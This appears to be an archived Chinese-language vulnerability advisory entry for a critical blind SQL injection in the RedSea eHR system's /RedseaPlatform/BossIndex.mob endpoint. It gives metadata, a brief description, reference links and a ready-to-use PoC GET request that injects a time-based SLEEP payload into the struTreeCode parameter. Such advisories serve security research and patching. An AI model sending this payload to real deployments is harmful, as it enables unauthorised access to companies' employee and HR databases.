---
title: 红海云eHR /RedseaPlatform/BossIndex.mob SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,盲注
vendor: 红海云
product: 红海云eHR
published: '2025-12-05'
poc: Public
language: http
source: https://gobysec.net/updates#RedSea
biupoc_url: https://poc.biu.life/ti/0BjLiFMAwRVGi0u5S3eQ5r2tC_PeQBTZhXcAU3jxAkgBPLnk4jqAzZeDlUBbvDEGAc-AOS0rTf0ukj4_7_nTX1pqPqerc4lkfs41rNGnNzBudVnBlpE
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%BA%A2%E6%B5%B7%E4%BA%91eHR/%E7%BA%A2%E6%B5%B7%E4%BA%91eHR%E7%B3%BB%E7%BB%9Fpc.mob%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/6972
- https://ddpoc.com/DVB-2024-7662.html
- https://mrxn.net/jswz/redseaplatform-BossIndex-sqli.html
- https://www.ddpoc.com/DVB-2025-10336.html
- http://security.zone.ci/secarticles/wx/475263.html
- https://www.gm7.org/archives/17122
---

# 红海云eHR /RedseaPlatform/BossIndex.mob SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0BjLiFMAwRVGi0u5S3eQ5r2tC_PeQBTZhXcAU3jxAkgBPLnk4jqAzZeDlUBbvDEGAc-AOS0rTf0ukj4_7_nTX1pqPqerc4lkfs41rNGnNzBudVnBlpE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,盲注
- **影响产品**：红海云eHR
- **收录日期**：2025-12-05
- **PoC 状态**：Public

## 描述

红海云eHR 是一款企业人力资源管理系统。该漏洞存在于 /RedseaPlatform/BossIndex.mob 接口中，攻击者可以通过构造恶意的SQL语句注入，获取数据库中的敏感信息或执行任意SQL命令。

## PoC

```http
GET /RedseaPlatform/BossIndex.mob?method=getNewStaffJoin&struTreeCode='+AND+(SELECT+3266+FROM+(SELECT(SLEEP(5)))ShXk)+AND+'qmyT'='qmyT HTTP/1.1
```

独立文件：[`pocs/2025/2025_红海云ehr-redseaplatform-bossindex-mob-sql-注入漏洞.http`](../../pocs/2025/2025_红海云ehr-redseaplatform-bossindex-mob-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#RedSea
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%BA%A2%E6%B5%B7%E4%BA%91eHR/%E7%BA%A2%E6%B5%B7%E4%BA%91eHR%E7%B3%BB%E7%BB%9Fpc.mob%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/6972
- https://ddpoc.com/DVB-2024-7662.html
- https://mrxn.net/jswz/redseaplatform-BossIndex-sqli.html
- https://www.ddpoc.com/DVB-2025-10336.html
- http://security.zone.ci/secarticles/wx/475263.html
- https://www.gm7.org/archives/17122
